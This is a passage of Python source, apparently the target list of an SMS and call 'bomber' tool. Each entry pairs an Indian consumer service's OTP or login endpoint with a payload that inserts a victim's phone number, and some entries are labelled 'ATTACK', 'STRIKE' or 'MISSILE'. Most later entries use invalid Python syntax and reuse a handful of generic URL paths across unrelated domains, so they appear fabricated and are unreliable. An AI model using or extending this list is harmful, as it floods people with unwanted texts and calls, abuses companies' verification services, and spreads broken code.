    {"name": "📞 Servetel BLAST", "url": lambda p, d: "https://api.servetel.in/v1/auth/otp", "method": "POST", "data": lambda p, d: f"mobile_number={p}"},
    {"name": "🍔 Swiggy Call ATTACK", "url": lambda p, d: "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "data": lambda p, d: f'{{"mobile":"{p}"}}'},
    {"name": "🏦 Tata Capital STRIKE", "url": lambda p, d: "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "data": lambda p, d: f'{{"phone":"{p}","isOtpViaCallAtLogin":"true"}}'},
    {"name": "📚 Doubtnut MISSILE", "url": lambda p, d: "https://api.doubtnut.com/v4/student/login", "method": "POST", "data": lambda p, d: f'{{"phone_number":"{p}","language":"en"}}'},
    {"name": "🚗 GoPink Cabs STORM", "url": lambda p, d: "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php", "method": "POST", "data": lambda p, d: f"check_mobile_number=1&contact={p}"},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pharmeasy SMS', 'url': 'https://pharmeasy.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Jupiter WhatsApp', 'url': 'https://jupiter.money/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Swiggy WhatsApp', 'url': 'https://swiggy.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Meesho Call', 'url': 'https://meesho.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Swiggy WhatsApp', 'url': 'https://swiggy.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pokerbaazi WhatsApp', 'url': 'https://pokerbaazi.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo SMS', 'url': 'https://goibibo.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Amazon Call', 'url': 'https://amazon.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Gokwik SMS', 'url': 'https://gokwik.co/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Wakefit Call', 'url': 'https://wakefit.co/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Doubtnut SMS', 'url': 'https://doubtnut.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit Call', 'url': 'https://blinkit.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Olacabs Call', 'url': 'https://olacabs.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook SMS', 'url': 'https://khatabook.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo SMS', 'url': 'https://goibibo.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Cred SMS', 'url': 'https://cred.club/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Instamart WhatsApp', 'url': 'https://instamart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Meesho Call', 'url': 'https://meesho.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Flipkart Call', 'url': 'https://flipkart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra WhatsApp', 'url': 'https://myntra.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Dmart Call', 'url': 'https://dmart.ready.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Dmart Call', 'url': 'https://dmart.ready.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Meesho Call', 'url': 'https://meesho.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Api-Gateway Call', 'url': 'https://api-gateway.juno.lenskart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo SMS', 'url': 'https://goibibo.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Cred SMS', 'url': 'https://cred.club/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Pharmeasy SMS', 'url': 'https://pharmeasy.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Swiggy WhatsApp', 'url': 'https://swiggy.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Blinkit Call', 'url': 'https://blinkit.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Goibibo SMS', 'url': 'https://goibibo.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Meesho SMS', 'url': 'https://meesho.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Meesho WhatsApp', 'url': 'https://meesho.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Swiggy Call', 'url': 'https://swiggy.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': '1Mg SMS', 'url': 'https://1mg.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Jupiter WhatsApp', 'url': 'https://jupiter.money/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Khatabook Call', 'url': 'https://khatabook.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Myntra WhatsApp', 'url': 'https://myntra.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Dmart SMS', 'url': 'https://dmart.ready.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Gokwik Call', 'url': 'https://gokwik.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Ajio Call', 'url': 'https://ajio.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Cred WhatsApp', 'url': 'https://cred.club/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart Call', 'url': 'https://flipkart.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato WhatsApp', 'url': 'https://zomato.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Makemytrip SMS', 'url': 'https://makemytrip.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Olacabs Call', 'url': 'https://olacabs.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit Call', 'url': 'https://blinkit.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
